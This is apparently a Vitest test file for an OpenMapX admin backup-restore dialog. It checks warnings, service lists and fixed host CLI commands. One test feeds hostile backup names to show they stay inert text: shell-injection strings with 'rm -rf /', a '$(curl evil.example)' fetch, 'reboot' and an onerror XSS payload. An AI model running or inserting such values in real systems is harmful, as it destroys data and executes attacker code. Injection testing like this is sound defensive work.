// @vitest-environment jsdom

import type { AdminServiceBackup } from "@openmapx/core/api-contracts";
import type { ReactNode } from "react";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { AdminJobEffectsProvider } from "@/lib/admin/adminJobEffects";
import { cleanup, createQueryWrapper, render, screen, userEvent, within } from "@/test";

vi.mock("next-intl", async () => (await import("@/test/intl")).mockNextIntlWithCatalog());
vi.mock("@/integration-api/runtime/EnvProvider", () => ({
  useEnv: () => ({ apiUrl: "http://test.local" }),
}));
const toast = vi.fn();
vi.mock("../shared/AdminToast", () => ({ useAdminToast: () => toast }));

const fetchMock = vi.fn();
vi.stubGlobal("fetch", fetchMock);

import { BackupRestoreDialog, HOST_RESTORE_COMMANDS } from "./BackupRestoreDialog";

const noop = () => {};

/** The host commands exactly as the CLI defines `backup verify` and `backup restore`. */
const FIXED_COMMANDS = [
  "openmapx backup verify <name>",
  "openmapx backup restore <name> --stop-running",
  "openmapx backup restore <name> --services <service> --stop-running",
];

function backupWith(serviceIds: string[], extra: Partial<AdminServiceBackup> = {}) {
  return {
    name: "backup-1",
    createdAt: "2026-12-01T04:23:00.000Z",
    purpose: "manual",
    scope: "services",
    restorable: true,
    components: serviceIds.map((serviceId) =>
      serviceId === "postgis"
        ? { kind: "database", serviceId, sizeBytes: 2048 }
        : { kind: "volume", serviceId, volumeId: `${serviceId}-data`, sizeBytes: 1024 },
    ),
    serviceCount: serviceIds.length,
    volumeCount: serviceIds.length,
    totalBytes: 1024 * serviceIds.length,
    ...extra,
  } satisfies AdminServiceBackup;
}

function instanceBackup(): AdminServiceBackup {
  const backup = backupWith(["postgis", "valhalla"], { scope: "instance", purpose: "scheduled" });
  return {
    ...backup,
    components: [
      ...backup.components,
      { kind: "recovery-kit", sizeBytes: 512 },
      { kind: "extension-state", sizeBytes: 256 },
    ],
  };
}

/** The text of every command block the dialog shows. */
function shownCommands(dialog: HTMLElement) {
  return [...dialog.querySelectorAll("pre code")].map((node) => node.textContent);
}

let wrapper: ({ children }: { children: ReactNode }) => ReactNode;
beforeEach(() => {
  const Query = createQueryWrapper();
  wrapper = ({ children }) => (
    <Query>
      <AdminJobEffectsProvider>{children}</AdminJobEffectsProvider>
    </Query>
  );
  fetchMock.mockImplementation(async (input: string) => {
    throw new Error(`Unexpected request ${new URL(input).pathname}`);
  });
});
afterEach(() => {
  cleanup();
  fetchMock.mockReset();
  toast.mockReset();
});

describe("BackupRestoreDialog", () => {
  it("previews a host restore and sends nothing", async () => {
    const user = userEvent.setup();
    const onClose = vi.fn();
    render(
      <BackupRestoreDialog backup={backupWith(["postgis", "traefik"])} open onClose={onClose} />,
      { wrapper },
    );
    const dialog = screen.getByRole("dialog", { name: "Restore on the host" });
    expect(within(dialog).queryByRole("checkbox")).toBeNull();
    expect(within(dialog).queryByRole("switch")).toBeNull();
    expect(within(dialog).queryByRole("button", { name: "Restore" })).toBeNull();
    expect(
      within(dialog)
        .getAllByRole("button")
        .map((button) => button.textContent),
    ).toEqual(["Close"]);
    await user.click(within(dialog).getByRole("button", { name: "Close" }));
    expect(onClose).toHaveBeenCalledOnce();
    expect(fetchMock).not.toHaveBeenCalled();
    expect(toast).not.toHaveBeenCalled();
  });

  it("warns that a restore overwrites current data and replays later erasures", () => {
    render(<BackupRestoreDialog backup={backupWith(["postgis"])} open onClose={noop} />, {
      wrapper,
    });
    expect(
      screen.getByText(
        "Restoring overwrites the selected services’ data. Changes since the backup are lost. Restoring the OpenMapX database also signs everyone out, ends link and list sharing, cancels invitations and clears stored provider approvals. Check environment overrides first.",
      ),
    ).toBeVisible();
    expect(
      screen.getByText(
        "Before the API restarts, the restore replays later account erasures. If replay stops, keep the API and Data Manager offline and follow the guide.",
      ),
    ).toBeVisible();
  });

  it("shows the fixed host commands, taken from the CLI's own syntax", () => {
    render(<BackupRestoreDialog backup={backupWith(["postgis"])} open onClose={noop} />, {
      wrapper,
    });
    expect(Object.values(HOST_RESTORE_COMMANDS)).toEqual(FIXED_COMMANDS);
    expect(shownCommands(screen.getByRole("dialog"))).toEqual(FIXED_COMMANDS);
    expect(screen.getByRole("link", { name: "Restore guide" })).toHaveAttribute(
      "href",
      "https://docs.openmapx.org/administration/backup-and-restore/#restoring",
    );
  });

  it.each([
    "nightly; rm -rf / #",
    "$(curl evil.example) `id` && reboot",
    "<img src=x onerror=alert(1)>",
    "line\nbreak --services all",
  ])("shows the untrusted backup name %j only as data, never in a command", (name) => {
    render(
      <BackupRestoreDialog
        backup={backupWith(["postgis", "evil;$(id)"], { name })}
        open
        onClose={noop}
      />,
      { wrapper },
    );
    const dialog = screen.getByRole("dialog");
    const samples = [...dialog.querySelectorAll("samp")];
    expect(samples.map((node) => node.textContent)).toEqual([name]);
    expect(samples[0]?.children).toHaveLength(0);
    expect(dialog.querySelector("img")).toBeNull();
    expect(shownCommands(dialog)).toEqual(FIXED_COMMANDS);
    for (const command of shownCommands(dialog)) {
      expect(command).not.toContain(name);
      expect(command).not.toContain("evil");
    }
    expect(fetchMock).not.toHaveBeenCalled();
  });

  it("names each restorable service's database and volumes, together", () => {
    render(
      <BackupRestoreDialog backup={backupWith(["postgis", "traefik"])} open onClose={noop} />,
      { wrapper },
    );
    const list = screen.getByRole("list", { name: "Services this backup can restore" });
    const items = within(list).getAllByRole("listitem");
    expect(items.map((item) => item.textContent)).toEqual([
      expect.stringMatching(/^postgis.*Database/),
      expect.stringMatching(/^traefik.*Volume traefik-data/),
    ]);
    expect(
      screen.getByText("A service's database and volumes are restored together."),
    ).toBeVisible();
  });

  it("never offers the recovery kit or the extension state", () => {
    render(<BackupRestoreDialog backup={instanceBackup()} open onClose={noop} />, { wrapper });
    const list = screen.getByRole("list", { name: "Services this backup can restore" });
    expect(within(list).getAllByRole("listitem")).toHaveLength(2);
    expect(within(list).queryByText(/recovery kit|extension state/i)).toBeNull();
    expect(
      screen.getByText(
        "Not part of a restore on this host: the recovery kit and the extension state.",
      ),
    ).toBeVisible();
  });

  it("says when a backup holds no service data to restore", () => {
    render(
      <BackupRestoreDialog
        backup={{ ...backupWith([]), components: [{ kind: "recovery-kit", sizeBytes: 512 }] }}
        open
        onClose={noop}
      />,
      { wrapper },
    );
    expect(
      screen.getByText("This backup holds no service data that can be restored on this host."),
    ).toBeVisible();
    expect(screen.queryByRole("list", { name: "Services this backup can restore" })).toBeNull();
    expect(shownCommands(screen.getByRole("dialog"))).toEqual([FIXED_COMMANDS[0]]);
  });

  it("names the unknown parts of a backup this release cannot restore whole", () => {
    const backup = backupWith(["postgis"], { restorable: false });
    render(
      <BackupRestoreDialog
        backup={{
          ...backup,
          components: [
            ...backup.components,
            { kind: "future-kind", sizeBytes: 1024 },
            { kind: "future-kind", sizeBytes: 512 },
          ],
        }}
        open
        onClose={noop}
      />,
      { wrapper },
    );
    expect(screen.getByText(/This release cannot restore the whole backup/)).toBeVisible();
    expect(screen.getByText("This release does not know these parts: future-kind.")).toBeVisible();
    expect(shownCommands(screen.getByRole("dialog"))).toEqual([
      FIXED_COMMANDS[0],
      FIXED_COMMANDS[2],
    ]);
    expect(
      screen.getByText("Not part of a restore on this host: parts this release does not know."),
    ).toBeVisible();
    const list = screen.getByRole("list", { name: "Services this backup can restore" });
    expect(within(list).getAllByRole("listitem")).toHaveLength(1);
  });

  it("names an unknown scope of a backup this release cannot restore whole", () => {
    render(
      <BackupRestoreDialog
        backup={backupWith(["postgis"], { restorable: false, scope: "future-scope" })}
        open
        onClose={noop}
      />,
      { wrapper },
    );
    expect(screen.getByText("This backup has an unknown scope: future-scope.")).toBeVisible();
    expect(shownCommands(screen.getByRole("dialog"))).toEqual([
      FIXED_COMMANDS[0],
      FIXED_COMMANDS[2],
    ]);
    expect(screen.queryByText(/does not know these parts/)).toBeNull();
    expect(screen.queryByText(/^Not part of a restore/)).toBeNull();
    expect(screen.getByRole("list", { name: "Services this backup can restore" })).toBeVisible();
  });
});
